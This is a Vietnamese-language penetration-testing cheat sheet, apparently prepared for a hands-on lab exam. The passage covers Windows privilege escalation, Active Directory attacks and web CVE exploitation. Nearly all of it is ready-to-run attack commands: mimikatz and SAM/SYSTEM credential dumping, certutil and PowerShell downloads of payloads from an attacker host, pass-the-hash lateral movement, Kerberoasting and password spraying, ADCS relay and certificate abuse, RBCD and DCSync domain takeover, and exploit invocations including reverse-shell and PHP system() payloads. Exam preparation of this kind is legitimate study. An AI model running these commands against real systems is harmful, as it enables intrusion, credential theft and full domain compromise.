| **CVE-2026-50656 RoguePlanet** | Win10/11 (Defender race) | repo `MSNightmare/RoguePlanet`, chạy `RoguePlanet.exe`; xác suất, không dùng trên Server |
| **CVE-2026-50343 Dark Elevator** | Win11 25H2, InstallService DLL | repo `Rat5ak/CVE-2026-50343-InstallService-EoP`, `isrun.exe shell` |
| **CVE-2026-81963 TrustedHive** | Win11 23H2-26H1, Server 2025 | repo `dis0rder0x00/TrustedHive`, prebuilt |
| **CVE-2026-68820 afd.sys UAF** | Win10/11/Server | PoC công khai, race condition |
| **CVE-2026-85880 ALPC** | Win10 1809+/Server 2019+ | heap overflow, PoC nếu có |
| **CVE-2026-21519 DWM** | Win10/11 | type confusion |
| **CVE-2026-33824 IKEEXT** | Windows IKEEXT | RCE pre-auth qua IKEv2 (port 500/4500) |
| **CVE-2025-29824 CLFS** | Win10/11 | repo `uname1able/CVE-2025-29824`, `encrypter15/CVE-2025-29824` |
| **CVE-2025-62215** | Windows kernel race | PoC C++ |
| **CVE-2024-30088** | Win10/Server 2022 Win32k | PoC token swap |
| **CVE-2023-21768** | afd.sys | PoC Win10/Server 2022 |
| **CVE-2024-35250** | Windows kernel | PoC |

Danh sách tổng hợp LPE Windows: `https://github.com/MzHmO/Exploit-Street`.

Lưu ý:
- Kiểm tra patch level/build trước khi chọn PoC.
- Nhiều PoC yêu cầu compile bằng MSVC/Visual Studio trên Windows; nếu có sẵn binary trong repo thì dùng luôn.
- Có thể upload PoC qua `evil-winrm` / `certutil` / SMB share.

## 7. Credential hunting (Windows)

```cmd
cmdkey /list
dir /s /b C:\Users\*pass* C:\Users\*cred* C:\Users\*vnc* C:\Users\*.config C:\Users\*.kdbx C:\Users\*.rdp 2>nul
findstr /si password *.xml *.ini *.txt *.config *.bat *.ps1 *.cmd 2>nul
type C:\Windows\Panther\unattend.xml
type C:\Windows\System32\Sysprep\unattend.xml
type C:\Unattend.xml
reg query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Uninstall"
```

PowerShell:

```powershell
Get-ChildItem -Path C:\Users -Recurse -Include *pass*,*cred*,*vnc*,*.kdbx,*.rdp,*.config -ErrorAction SilentlyContinue |
  Select-Object FullName
Get-Content C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt -ErrorAction SilentlyContinue
Get-ChildItem C:\inetpub\wwwroot -Recurse -Include web.config,*.config -ErrorAction SilentlyContinue
```

Vị trí hay có:
- `C:\Windows\Panther\unattend.xml`, `C:\Unattend.xml`, `Sysprep\unattend.xml`
- `C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`
- `C:\inetpub\wwwroot\web.config`, `C:\inetpub\wwwroot\*.config`
- `C:\ProgramData\`, `C:\Program Files\`, `C:\Users\Public\`
- `C:\Users\<user>\Documents`, `Desktop`, `Downloads`
- IIS `applicationHost.config` (`C:\Windows\System32\inetsrv\config\applicationHost.config`)
- Registry: Winlogon, VNC, Putty, mRemoteNG, RDCMan
- `C:\Windows\Temp`, `C:\$Recycle.Bin`
- Shares: `net share`, `nxc smb --shares`

Dump credential:

```cmd
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "lsadump::sam" "lsadump::secrets" "exit"
```

```cmd
reg save HKLM\SAM C:\Temp\sam
reg save HKLM\SYSTEM C:\Temp\system
```

```bash
impacket-secretsdump -sam sam -system system LOCAL
```

## 8. AppLocker / PowerShell bị hạn chế

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\SrpV2 /s
Get-AppLockerPolicy -Effective | Format-List
```

- Chạy `powershell -ep bypass -nop`.
- Dùng `C:\Windows\Temp`, `C:\ProgramData`, `C:\Users\Public`.
- Chạy C# qua `Add-Type` hoặc compile bằng `csc.exe`.
- Nếu AppLocker chặn `.exe` trong user dir: thử `C:\Windows\Temp`, `C:\ProgramData`, hoặc dùng `powershell`/`msbuild`/`rundll32`.
- Tải file bằng `certutil`, `bitsadmin`, `curl.exe`, `Invoke-WebRequest`, SMB share (`\\<KALI>\share`).

## 9. File transfer (Kali <-> Windows)

```bash
# Kali
cd /home/kali/OnThi_2026
python3 -m http.server 8000
impacket-smbserver share /home/kali/OnThi_2026/tools -smb2support
```

```cmd
:: Windows tải từ HTTP
certutil -urlcache -split -f http://<KALI>:8000/file.exe C:\Windows\Temp\file.exe
powershell -c "iwr http://<KALI>:8000/file.exe -OutFile C:\Windows\Temp\file.exe"
curl.exe -o C:\Windows\Temp\file.exe http://<KALI>:8000/file.exe

:: Windows qua SMB
copy \\<KALI>\share\file.exe C:\Windows\Temp\file.exe
```

Với `evil-winrm`:

```text
upload /home/kali/OnThi_2026/tools/windows/GodPotato-NET4.exe C:\Windows\Temp\GodPotato.exe
download C:\Users\Administrator\Desktop\proof.txt
```

## 10. Lateral movement / hash

```bash
# WinRM
evil-winrm -i <IP> -u <user> -p <pass>
evil-winrm -i <IP> -u <user> -H <NTHASH>

# SMB / PsExec / WMI
nxc smb <IP> -u <user> -p <pass> -x whoami
nxc smb <IP> -u <user> -H <NTHASH> -x whoami
impacket-psexec <domain>/<user>:<pass>@<IP>
impacket-psexec -hashes :<NTHASH> <domain>/<user>@<IP>
impacket-wmiexec -hashes :<NTHASH> <domain>/<user>@<IP>

# RDP
xfreerdp3 /v:<IP> /u:<user> /p:<pass> /cert:ignore +clipboard
```

## 11. Flag search

```cmd
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
type C:\Users\*\Desktop\*.txt 2>nul
```

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue |
  Select-Object FullName,Length,LastWriteTime
```

## 12. Thứ tự ưu tiên

1. `whoami /priv` -> SeImpersonate/SeBackup/SeDebug/SeTakeOwnership.
2. Service: unquoted path, weak ACL, weak binary/folder, DLL hijacking.
3. Credential hunting (unattend, PS history, config, cmdkey, shares).
4. AlwaysInstallElevated / scheduled tasks / UAC.
5. Kernel PoC theo build (RoguePlanet, TrustedHive, Dark Elevator, afd.sys, CLFS).
6. Lateral movement bằng hash/credential tìm được.

## 13. Lưu ý

- DLL hijacking cần biết đúng tên DLL + thư mục + thời điểm nạp. Dùng procmon/winPEAS, kiểm tra `icacls`.
- Khi compile DLL bằng mingw, chú ý kiến trúc 64-bit (`x86_64-w64-mingw32-gcc`).
- Nếu service không restart được, tìm service khác hoặc dùng scheduled task/trigger app.
- Luôn kiểm tra `whoami /all` sau khi có shell mới; lưu output vào file.
- Không reboot máy nếu không cần thiết.


---
# FILE: 05_AD_ATTACKS.md
---

# 05. ACTIVE DIRECTORY ATTACKS (2025-2026)

> 1 máy là AD (Domain Controller). Đường vào thường từ:
> - Credential reuse từ Linux/Windows workstation.
> - Domain user (low-priv) -> ADCS / ACL / Kerberos / coercion.
> - Windows workstation đã chiếm -> lấy hash/credential domain.
>
> CVE mới cần nhớ: **BadSuccessor (CVE-2025-53779)**, **Certighost (CVE-2026-54121)**, **LDAP Switcheroo (CVE-2026-70229)**, **NTLM Reflection (CVE-2025-33073)**, **ADCS ESC8/ESC17**.

## 1. Phát hiện DC và enum cơ bản

Ports DC: `53, 88, 135, 139, 389, 445, 464, 636, 3268, 3269, 3389, 5985, 5986, 9389`.

```bash
nmap -Pn -n -p 53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389 -sV <DC>
nxc smb <DC>
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol --trusted-for-delegation --admin-count
nxc smb <DC> -u <USER> -p <PASS> --shares
```

Nếu chưa có user: thử null/guest, SMB shares, GPP, RID brute, username từ web/PDF/email.

```bash
nxc smb <DC> -u '' -p '' --shares --users
rpcclient -U '' -N <DC> -c 'enumdomusers; enumdomgroups; querydominfo'
impacket-lookupsid <DC>
```

BloodHound:

```bash
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
# hoặc
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound -c All --dns-server <DC>
```

Sau đó mở BloodHound (hoặc phân tích JSON) tìm đường: GenericAll, GenericWrite, WriteOwner, WriteDACL, ForceChangePassword, AddMember, WriteSPN, AllowedToAct, DCSync, CreateChild.

## 2. Kerberos

Đồng bộ giờ trước khi dùng Kerberos:

```bash
sudo ntpdate <DC> 2>/dev/null || sudo rdate -n <DC>
# hoặc chỉnh tay nếu lệch ít
date -u
```

### 2.1 AS-REP Roasting (user không cần pre-auth)

```bash
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC> -usersfile users.txt -format hashcat -outputfile asrep.txt
nxc ldap <DC> -u users.txt -p '' --asreproast asrep.txt
```

Crack:

```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
john --wordlist=/usr/share/wordlists/rockyou.txt asrep.txt
```

### 2.2 Kerberoasting (user có SPN)

```bash
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request -outputfile kerb.txt
nxc ldap <DC> -u <USER> -p <PASS> --kerberoasting kerb.txt
```

Crack:

```bash
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
```

### 2.3 Password spray

```bash
nxc smb <DC> -u users.txt -p 'Password123!' --continue-on-success
nxc ldap <DC> -u users.txt -p 'Password123!' --continue-on-success
nxc winrm <IP> -u users.txt -p 'Password123!' --continue-on-success
```

- Kiểm tra lockout: `nxc ldap <DC> -u <USER> -p <PASS> --pass-pol`.
- Không spray quá ngưỡng; timebox 5 phút.

### 2.4 Dùng ccache / Kerberos auth

```bash
impacket-getTGT <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
export KRB5CCNAME=<USER>.ccache
nxc smb <DC> -u <USER> -p '' -k --use-kcache
impacket-psexec -k -no-pass <DOMAIN>/<USER>@<TARGET>
```

## 3. ADCS (Certificate Services)

### 3.1 Enumerate

```bash
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -enabled -stdout
```

Chú ý:
- ESC1: template có `Enrollee Supplies Subject` + Client Authentication + enrollment rights.
- ESC8: Web Enrollment `/certsrv/` cho phép NTLM relay (không EPA).
- ESC17 (mới 2026): bypass SAN dù không có `ENROLLEE_SUPPLIES_SUBJECT` (tham khảo SpecterOps).
- Tìm CA name, template, enrollment endpoint.

### 3.2 ESC1 (template cho phép SAN)

```bash
certipy-ad req -u <USER>@<DOMAIN> -p <PASS> \
  -ca <CA_NAME> -template <TEMPLATE> \
  -upn administrator@<DOMAIN> -dc-ip <DC>
# -> administrator.pfx

certipy-ad auth -pfx administrator.pfx -dc-ip <DC>
# -> TGT + NTLM hash của administrator
```

Nếu template yêu cầu `dNSHostName`/`computer` thì thêm `-dns <dc>.<domain>`.

### 3.3 ESC8 (Web Enrollment + NTLM relay)

Điều kiện: CA Web Enrollment `/certsrv/` mở HTTP, không EPA; có account domain; có thể coerce DC/máy khác; CA và victim khác máy.

```bash
# Terminal 1: relay
impacket-ntlmrelayx -t http://<CA>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support

# Terminal 2: coerce DC
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI> METHOD=PetitPotam
# hoặc PetitPotam.py / printerbug.py
```

Nếu listener nằm sau pivot: dùng Ligolo `listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp` và đặt LISTENER = IP pivot.

Sau khi có `DC01.pfx`:

```bash
certipy-ad auth -pfx DC01.pfx -dc-ip <DC>
# -> TGT + NT hash của DC01$
impacket-secretsdump -k -no-pass <DOMAIN>/DC01$@<DC> -just-dc
```

### 3.4 ESC17 (2026)

- Lỗi cho phép đặt SAN dù template không bật `ENROLLEE_SUPPLIES_SUBJECT`.
- Dùng `certipy-ad find` bản mới để phát hiện; request như ESC1 với SAN/UPN.
- Tham khảo: SpecterOps / Mustafa Durukan.

### 3.5 Certighost (CVE-2026-54121)

- Lỗi ADCS cross-DC enrollment fallback: CA tin tưởng DC do attacker chỉ định; tạo computer account, dựng rogue SMB/LDAP, lấy cert của DC -> PKINIT -> NT hash/TGT.
- Điều kiện: user domain thấp, có ADCS, CA chưa patch tháng 7/2026.
- PoC: `https://github.com/aniqfakhrul/CVE-2026-54121` (repo `PoC/CVE-2026-54121`).

```bash
sudo python3 certighost.py -d <DOMAIN> -u <USER> -p '<PASS>' --dc-ip <DC>
# -> <DC>.pfx + .ccache
certipy-ad auth -pfx <DC>.pfx -dc-ip <DC>
```

### 3.6 Shadow Credentials

```bash
certipy-ad shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC>
certipy-ad auth -pfx <TARGET>.pfx -dc-ip <DC>
```

## 4. ACL / DACL abuse

Dùng BloodHound tìm đường, sau đó:

```bash
# GenericAll / WriteDACL
impacket-dacledit -action write -rights FullControl -principal <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>

# WriteOwner
impacket-owneredit -action write -new-owner <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>

# ForceChangePassword
impacket-changepasswd <DOMAIN>/<VICTIM>:<NEWPASS>@<DC> -newpass <NEWPASS>

# AddMember
net rpc group addmem "Domain Admins" <USER> -U "<DOMAIN>/<ADMIN>%<PASS>" -S <DC>

# WriteSPN -> targeted Kerberoast
impacket-addspn? / bloodyAD set object ...
```

Công cụ `bloodyAD` (nếu có): `bloodyAD -u user -p pass -d domain --host DC add groupMember ...`.

## 5. RBCD (Resource-Based Constrained Delegation)

```bash
# 1. Tạo computer account (mặc định MachineAccountQuota=10)
impacket-addcomputer <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -computer-name 'EVIL$' -computer-pass 'Pass123!'

# 2. Ghi RBCD lên target
impacket-rbcd -delegate-from 'EVIL$' -delegate-to '<TARGET>$' -action write -dc-ip <DC> <DOMAIN>/<USER>:<PASS>

# 3. Lấy service ticket impersonate administrator
impacket-getST -spn cifs/<TARGET>.<DOMAIN> -impersonate administrator -dc-ip <DC> <DOMAIN>/'EVIL$':'Pass123!'
export KRB5CCNAME=administrator@cifs_<TARGET>.<DOMAIN>@<DOMAIN>.ccache

# 4. Dùng ticket
impacket-psexec -k -no-pass <DOMAIN>/administrator@<TARGET>.<DOMAIN>
```

Lưu ý: kiểm tra `nxc ldap <DC> -u <USER> -p <PASS> -M maq`.

## 6. Delegation

```bash
impacket-findDelegation <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
```

- Unconstrained: `impacket-getST -spn ... -impersonate administrator`.
- Constrained: `impacket-getST -spn <spn> -impersonate administrator <DOMAIN>/<SERVICE>:<PASS>`.
- Protocol transition: S4U2Self + S4U2Proxy.

## 7. BadSuccessor (CVE-2025-53779)

- Windows Server 2025: dMSA (Delegated Managed Service Account).
- User có `CreateChild` trên một OU -> tạo dMSA -> gán `msDS-ManagedAccountPrecededByLink` tới Administrator + `msDS-DelegatedMSAState=2` -> KDC cấp ticket với quyền Administrator.
- Kiểm tra:

```bash
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
```

- Nếu vulnerable, dùng PoC:
  - `https://github.com/0xFuffM3/BadSuccessor-PoC` (repo `PoC/BadSuccessor-PoC`)
  - `SharpSuccessor` / `bloodyAD` / script LDAP.
- Sau khi có ccache của dMSA: dùng `impacket-psexec -k -no-pass` hoặc `certipy` để lấy hash.
- Patch tháng 8/2025; vẫn hữu ích nếu DC chưa patch hoặc có quyền hai phía.

## 8. LDAP Switcheroo (CVE-2026-70229)

- Relay NTLM SMB vào LDAP bind đã ký (bypass LDAP signing) bằng cách nhét payload vào cùng SASL record.
- Điều kiện: coerce được máy victim qua SMB, DC chưa patch tháng 10/2026 (KB5126646).
- PoC: `https://github.com/oOSH4rpZOo/CVE-2026-70229` (repo `PoC/CVE-2026-70229`), wrapper `grayhatkiller/switcheroo`.

```bash
# Terminal 1: listener (RBCD)
sudo python3 CVE-2026-70229.py -t ldap://<DC> -u <USER> -p '<PASS>' -d <DOMAIN> \
  --rbcd --delegate-to '<TARGET>$' --listen-ip <KALI>

# Terminal 2: coerce
printerbug.py '<DOMAIN>/<USER>:<PASS>'@<VICTIM> <KALI>
# hoặc PetitPotam / nxc coerce_plus
```

Sau đó `impacket-getST` / `certipy-ad auth` tùy payload (`--rbcd` hoặc `--shadow`).

## 9. NTLM Reflection (CVE-2025-33073)

- Điều kiện: user domain, tạo được DNS record, target không enforce SMB signing.
- Kiểm tra:

```bash
nxc smb <TARGET> -u <USER> -p <PASS> -M ntlm_reflection
```

- PoC: `https://github.com/mverschu/CVE-2025-33073` (repo `PoC/CVE-2025-33073`).

```bash
python3 CVE-2025-33073.py -u '<DOMAIN>\<USER>' -p '<PASS>' \
  --attacker-ip <KALI> --dns-ip <DC> --dc-fqdn <DC>.<DOMAIN> \
  --target <TARGET>.<DOMAIN> --target-ip <TARGET_IP>
```

- Kết hợp `impacket-ntlmrelayx` để dump SAM / relay.

## 10. Coercion

```bash
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI> METHOD=PetitPotam
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
```

Các kỹ thuật: PetitPotam (EFSRPC), PrinterBug (MS-RPRN), DFSCoerce, ShadowCoerce.

## 11. DCSync / dump domain

```bash
# Có quyền DA hoặc replication rights
impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC> -just-dc
nxc smb <DC> -u <USER> -p <PASS> --ntds
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:administrator"
```

Sau khi có hash `krbtgt`/`Administrator`:

```bash
nxc smb <DC> -u administrator -H <NTHASH> -x whoami
impacket-psexec -hashes :<NTHASH> <DOMAIN>/administrator@<DC>
```

## 12. GPP / LAPS / mật khẩu trong AD

```bash
impacket-Get-GPPPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
nxc smb <DC> -u <USER> -p <PASS> -M gpp_password
nxc ldap <DC> -u <USER> -p <PASS> -M laps
impacket-GetLAPSPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
nxc ldap <DC> -u <USER> -p <PASS> -M get-desc-users
nxc ldap <DC> -u <USER> -p <PASS> -M get-info-users
```

## 13. Flag trên DC / Windows AD

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue |
  Select-Object FullName,Length
type C:\Users\Administrator\Desktop\proof.txt
type C:\Users\Administrator\Desktop\local.txt
```

Thường 2 flag cuối nằm ở `C:\Users\Administrator\Desktop\` hoặc Desktop của user domain.

## 14. Thứ tự ưu tiên khi vào AD

1. Có domain user -> `nxc smb/ldap`, BloodHound.
2. `certipy-ad find -vulnerable` (ESC1/ESC8/ESC17), `nxc ldap -M adcs`.
3. `nxc ldap -M badsuccessor` (nếu Server 2025).
4. `nxc smb -M ntlm_reflection`; `nxc smb -M coerce_plus`.
5. Kerberoast / AS-REP / password spray.
6. ACL abuse / RBCD / delegation.
7. Certighost / LDAP Switcheroo / ESC8 (nếu có ADCS và chưa patch).
8. DCSync -> DA -> flag.

## 15. Lưu ý

- Luôn đồng bộ giờ trước khi dùng Kerberos.
- Luôn thêm `-dc-ip <DC>` và `--dns-server <DC>` khi qua pivot.
- `certipy-ad` bản mới có thể đổi cú pháp; dùng `-h`.
- Kiểm tra patch/build: `nxc smb <DC>` (OS build), `wmic os get buildnumber` trên DC.
- Nếu ADCS relay bị chặn do reflection: cần CA khác máy với victim (đề có thể bố trí CA riêng).
- Với ESC8 qua Ligolo: nhớ `listener_add` port 445/80 để DC gọi về.
- Không reset mật khẩu DA/Administrator nếu không cần; chỉ đọc flag và ghi bằng chứng.


---
# FILE: 06_WEB_CVE_2024-2026.md
---

# 06. WEB EXPLOITATION & CVE 2024-2026

> Không enum vhost/subdomain. Tập trung: **path ẩn, source/JS, backup/config, version, CVE mới, chuỗi web -> RCE**.
> Đề ưu tiên CVE sau 2023; chỉ 1-2 CVE 2023.

## 1. Quy trình web nhanh

```bash
whatweb -a 3 http://<IP>
curl -skI http://<IP>
nikto -h http://<IP> -C all
gobuster dir -u http://<IP> -w /usr/share/dirb/wordlists/common.txt \
  -x php,html,txt,bak,old,zip,js,json,xml,config,php.bak -t 30
ffuf -u http://<IP>/FUZZ -w /usr/share/dirb/wordlists/big.txt -fc 404 -t 30
feroxbuster -u http://<IP> -w /usr/share/dirb/wordlists/big.txt -x php,txt,bak,zip,js,json
```

Kiểm tra thêm:
- `robots.txt`, `sitemap.xml`, `.git/HEAD`, `.env`, backup, `config.php.bak`, `wp-config.php.bak`.
- Source HTML/JS: tìm endpoint, API, token, bucket S3.
- `searchsploit <product> <version>`; `nuclei -u http://<IP> -tags cve -severity critical,high`.
- Không bỏ qua HTTP/HTTPS ở port lạ (8080, 8081, 8088, 8090, 8181, 8888, 3000, 5000, 9000...).

## 2. Bảng CVE web 2024-2026 trọng tâm

| CVE / tên | Sản phẩm / phiên bản | Loại | PoC / lệnh nhanh |
|---|---|---|---|
| **CVE-2026-109618 / CVE-2026-109619 PHP2Shell** | PHP 5.4 - 8.5.11 (session.upload_progress) | Unauth RCE | `python3 poc.py -u http://T/index.php -c 'id>px.php' --fetch /px.php` |
| **CVE-2026-142748 NemesIIS** | IIS + ASP.NET Framework 3.5/4.6.2-4.8.1 | Unauth RCE | `python3 poc.py --target http://T` (marker); bản full: `nemesiis_poc.py --cmd whoami` |
| **CVE-2026-85706 GitLab** | GitLab CE/EE 18.7-19.3.1 | Unauth file read | `python3 exploit.py http://<IP> --read /etc/passwd` |
| **CVE-2025-55182 React2Shell** | React Server Components 19.0-19.2 / Next.js 14.3-16.0.6 | Unauth RCE | `python3 react2shell-poc.py -t http://T --check`; `-c 'id'` |
| **CVE-2025-29927 Next.js** | Next.js < 12.3.5/13.5.9/14.2.25/15.2.3 | Auth bypass | Header `x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware` |
| **CVE-2025-24813 Tomcat** | Tomcat 9.0.0-9.0.98 / 10.1.0-10.1.34 / 11.0.0-11.0.2 | Deserialization RCE | Partial PUT + session; `python3 exploit.py ...` |
| **CVE-2025-49113 Roundcube** | Roundcube <= 1.5.9 / 1.6.10 | Post-auth PHP object injection | `python3 CVE-2025-49113.py <url> <user> <pass> <cmd>` |
| **CVE-2025-32432 Craft CMS** | Craft CMS 3.x/4.x/5.x <= 5.6.16 | Unauth RCE | `python3 exploit.py -u http://T -c 'id'` |
| **CVE-2024-4577 PHP-CGI** | PHP 8.1<8.1.29, 8.2<8.2.20, 8.3<8.3.8 trên Windows | RCE | `python watchTowr-vs-php_cve-2024-4577.py -c "<?php system('whoami');?>" -t http://T/test.php` |
| **CVE-2024-23897 Jenkins** | Jenkins <= 2.441 / LTS <= 2.426.2 | File read -> RCE | `java -jar jenkins-cli.jar -s http://T:8080 -http help 1 "@/etc/passwd"` |
| **CVE-2024-27198 TeamCity** | TeamCity <= 2023.11.3 | Auth bypass -> RCE | `python3 RCity.py -t http://T:8111 -c id` |
| **CVE-2024-4040 CrushFTP** | CrushFTP v10 | Auth bypass / file read | `python3 CVE-2024-4040.py http://T:8080 --valid_username crushadmin` |
| **CVE-2024-4879 ServiceNow** | ServiceNow Now Platform (Jelly template) | Unauth RCE | `nuclei -t CVE-2024-4879.yaml` hoặc `python3 exp.py -i https://T` |
| **CVE-2024-37085 VMware ESXi** | ESXi | AD auth bypass | Thêm group `ESX Admins` chứa user domain |
| **CVE-2025-31324 SAP NetWeaver** | SAP NetWeaver AS Java | Unauth upload RCE | `/developmentserver/metadatauploader` |
| **CVE-2025-1974 ingress-nginx** | ingress-nginx | Unauth RCE | Admission webhook |
| **CVE-2025-0282 Ivanti** | Ivanti Connect Secure | Unauth RCE | PoC công khai |

CVE 2023 dự phòng (đề có thể có 1-2):
- **CVE-2023-6553** Backup Migration WordPress <= 1.3.7 (LFI -> RCE bằng php filter chain).
- **CVE-2023-23752** Joomla 4.0-4.2.7 (info disclosure).
- **CVE-2023-32233 / CVE-2023-4911 / CVE-2023-0386** (kernel Linux).

## 3. Chi tiết các CVE web mới

### 3.1 PHP2Shell (CVE-2026-109618 / 109619)

- Ảnh hưởng: PHP có `session.upload_progress.enabled = On` (mặc định), nhiều phiên bản từ 5.4 đến 8.5.11.
- Bản vá: 8.2.35, 8.3.36, 8.4.27, 8.5.12.
- PoC:
  - `https://github.com/eness/php2shell-CVE-2026-109618-CVE-2026-109619-PoC` (repo `PoC/php2shell-...`)
  - `https://github.com/vitalelele/CVE-2026-109618-PoC`
- Lệnh:

```bash
python3 poc.py -u http://<IP>/index.php -c 'id>px.php' --fetch /px.php
# lệnh bị giới hạn 14 byte; dùng sh</tmp/c để chạy script dài
```

- Không cần credentials, không cần upload endpoint; chỉ cần một request HTTP tới PHP.
- Kiểm tra nhanh version PHP qua header/`phpinfo`/error.

### 3.2 NemesIIS (CVE-2026-142748)

- Ảnh hưởng: IIS + ASP.NET Framework (3.5 và 4.6.2-4.8.1), trang IIS mặc định cũng đủ.
- Bản vá: cumulative update .NET 2026-12-08.
- PoC: `https://github.com/dinosn/CVE-2026-142748` (repo `PoC/CVE-2026-142748`), `amartinsec/...-POC` (full command exec), `r0otsec/nemesiis-poc`.

```bash
# Marker PoC (dinosn): chứng minh code execution, không chạy lệnh tùy ý
python3 poc.py --target http://<IP>
# Bản full command exec (amartinsec / r0otsec):
python3 nemesiis_poc.py --target http://<IP> --cmd "whoami"
python3 nemesiis_poc.py --target http://<IP> --interactive
```

- Dấu hiệu: IIS, ASP.NET, header `X-Powered-By: ASP.NET`, lỗi ASP.NET chi tiết.
- Có thể dùng `curl` thủ công nếu không có script; xem README repo.

### 3.3 GitLab CVE-2026-85706

- Ảnh hưởng: GitLab CE/EE 18.7-19.1.7, 19.2.0-19.2.5, 19.3.0-19.3.1.
- Bản vá: 19.1.8 / 19.2.6 / 19.3.2.
- Điều kiện: có ít nhất 1 public project.
- PoC: `https://github.com/EQSTLab/CVE-2026-85706` (repo `PoC/CVE-2026-85706`).

```bash
python3 exploit.py http://<IP> --check
python3 exploit.py http://<IP> --read /etc/passwd
python3 exploit.py http://<IP> --read /var/opt/gitlab/gitlab-rails/etc/gitlab-secrets.json
# đổi project id nếu cần: --project 3
```

- Đọc file có ký tự `%` lỗi -> lộ nội dung trong response 400; đọc `gitlab-secrets.json`, `database.yml` -> credential -> RCE qua admin.
- Nếu file không có `%` lỗi: chỉ là oracle tồn tại (401).

### 3.4 React2Shell (CVE-2025-55182)

- Ảnh hưởng: React Server Components 19.0.0-19.2.0; Next.js App Router 14.3.0-canary.77 -> 16.0.6.
- PoC: `https://github.com/p3ta00/react2shell-poc` (repo `PoC/react2shell-poc`), `rvzsec/react2shell`.

```bash
# Repo p3ta00 (đã clone): react2shell-poc.py
python3 react2shell-poc.py -t http://<IP> --check
python3 react2shell-poc.py -t http://<IP> -c 'id'
python3 react2shell-poc.py -t http://<IP> -i
python3 react2shell-poc.py -t http://<IP> --revshell --lhost <LHOST> --lport <LPORT>

# Repo rvzsec: react2shell.py
# python3 react2shell.py check -t http://<IP>
# python3 react2shell.py exec -t http://<IP> -c 'id'
```

- Dấu hiệu: Next.js App Router, header `Next-Action`, lỗi RSC.
- Sau RCE: user thường (node/www-data) -> kernel LPE CopyFail.

### 3.5 Next.js CVE-2025-29927

- Bypass middleware auth:

```bash
curl -s http://<IP>/admin \
  -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'

curl -s http://<IP>/admin \
  -H 'x-middleware-subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware'
```

- Thử các biến thể `middleware`, `src/middleware`, `app/middleware` (tùy cấu trúc).
- Sau khi vào admin: tìm chức năng upload/template/console để RCE.

### 3.6 Tomcat CVE-2025-24813

- Điều kiện: `DefaultServlet readonly=false`, `PersistentManager` + `FileStore`.
- PoC: `https://github.com/fatkz/CVE-2025-24813` (repo `PoC/CVE-2025-24813`), `Mattb709/CVE-2025-24813-PoC...`.

```bash
java -jar ysoserial.jar CommonsCollections1 'bash -c ...' > payload.ser
python3 exploit_cve202524813.py http://<IP>:8080 payload.ser <session_id> /trigger
```

- Hoặc dùng script tổng hợp `python3 exploit.py <target_url> ...`.
- Kiểm tra PUT: `curl -X PUT http://<IP>:8080/test.txt -d test` -> 201.

### 3.7 Roundcube CVE-2025-49113

- Post-auth (cần user/pass webmail).
- PoC: `https://github.com/00xCanelo/CVE-2025-49113` (repo `PoC/CVE-2025-49113`).

```bash
python3 CVE-2025-49113.py https://<IP> user@domain 'P@ssw0rd' 'id'
```

- Lỗi PHP object injection trong xử lý tên file ảnh -> `Crypt_GPG_Engine` -> RCE.
- Kiểm tra version Roundcube (<=1.5.9 / 1.6.10).

### 3.8 Craft CMS CVE-2025-32432

- Unauth RCE qua `assets/generate-transform`, Yii2 behavior gadget + session poisoning.
- PoC: `https://github.com/cd-ratel/CVE-2025-32432` (repo `PoC/CVE-2025-32432`).

```bash
python3 exploit.py -u http://<IP> -c 'id'
# nếu cần session path:
python3 craftcms_rce.py -t http://<IP> --session-path /var/lib/php/sessions 'id'
```

### 3.9 PHP-CGI CVE-2024-4577

- Windows + PHP CGI + locale Chinese/Japanese/Korean (best-fit mapping).
- PoC: `https://github.com/watchtowrlabs/CVE-2024-4577` (repo `PoC/CVE-2024-4577`).

```bash
python watchTowr-vs-php_cve-2024-4577.py -c "<?php system('whoami');?>" -t http://<IP>/test.php
```

